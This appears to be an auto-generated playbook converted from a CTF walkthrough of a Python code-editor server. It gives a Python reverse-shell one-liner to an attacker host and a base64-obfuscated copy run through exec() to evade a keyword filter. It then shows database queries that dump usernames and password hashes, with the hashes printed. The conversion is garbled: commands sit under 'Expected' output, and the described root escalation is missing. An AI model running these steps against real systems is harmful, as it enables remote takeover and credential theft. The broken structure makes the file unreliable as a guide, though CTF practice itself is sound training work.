---
id: challenge-walkthrough-98a20b
name: Walkthrough (c3e07c)
description: 1, Recon Page Check Very sadly, It still not worked. Then I guess we can use ssh to login, the fact told us I am right, 2, shell as root When I want to check the source code of backy.sh, I can only see the messy code. The work flow I guess would be Back up and synchronize the specified path, and then save it to the destination directory For root, same process but /root is blacklisted, Then just download it to your local machine and extract it, you can get the id_rsa of root shell, and you can also use it to login as root.
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [python, hashcat]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-2170caa77575
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-2170caa77575.json` (`TECH-E7E16BD8893859CA`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 3072 b5:b9:7c:c4:50:32:95:bc:c2:65:17:df:51:a2:7a:bd (RSA) | 256 94:b5:25:54:9b:68:af:be:40:e1:1d:a8:6b:85:0d:01 (ECDSA) |_ 256 12:8c:dc:97:ad:86:00:b4:88:e2:29:cf:69:b5:65:96 (ED25519) 5000/tcp open http Gunicorn 20.0.4 |_http-title: Python Code Editor |_http-server-header: gunicorn/20.0.4 Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
export RHOST="{target_ip}";export RPORT=443;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [](http://{target_ip}:5000/#) Use of restricted keywords is not allowed.

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
import base64

# Base64 编码的字符串
encoded_code = "ZXhwb3J0IFJIT1NUPSIxMC4xMC4xNi4xMiI7ZXhwb3J0IFJQT1JUPTQ0MztweXRob24zIC1jICdpbXBvcnQgc3lzLHNvY2tldCxvcyxwdHk7cz1zb2NrZXQuc29ja2V0KCk7cy5jb25uZWN0KChvcy5nZXRlbnYoIlJIT1NUIiksaW50KG9zLmdldGVudigiUlBPUlQiKSkpKTtbb3MuZHVwMihzLmZpbGVubygpLGZkKSBmb3IgZmQgaW4gKDAsMSwyKV07cHR5LnNwYXduKCIvYmluL2Jhc2giKSc="

# 解码为原始代码
decoded_code = base64.b64decode(encoded_code).decode('utf-8')

print("🔍 解码后的代码如下：\n")
print(decoded_code)

# 执行代码（⚠️ 小心使用）
exec(decoded_code)
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** print([u.username for u in db.session.query(User).all()]) print([u.password for u in db.session.query(User).all()])

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ['development', 'martin'] ['759b74ce43947f5f4c91aeddc3e5bad3', '3de6f30c4a09c27fc71932bfc68474be']

## Placeholders to review

`RHOST`, `RPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
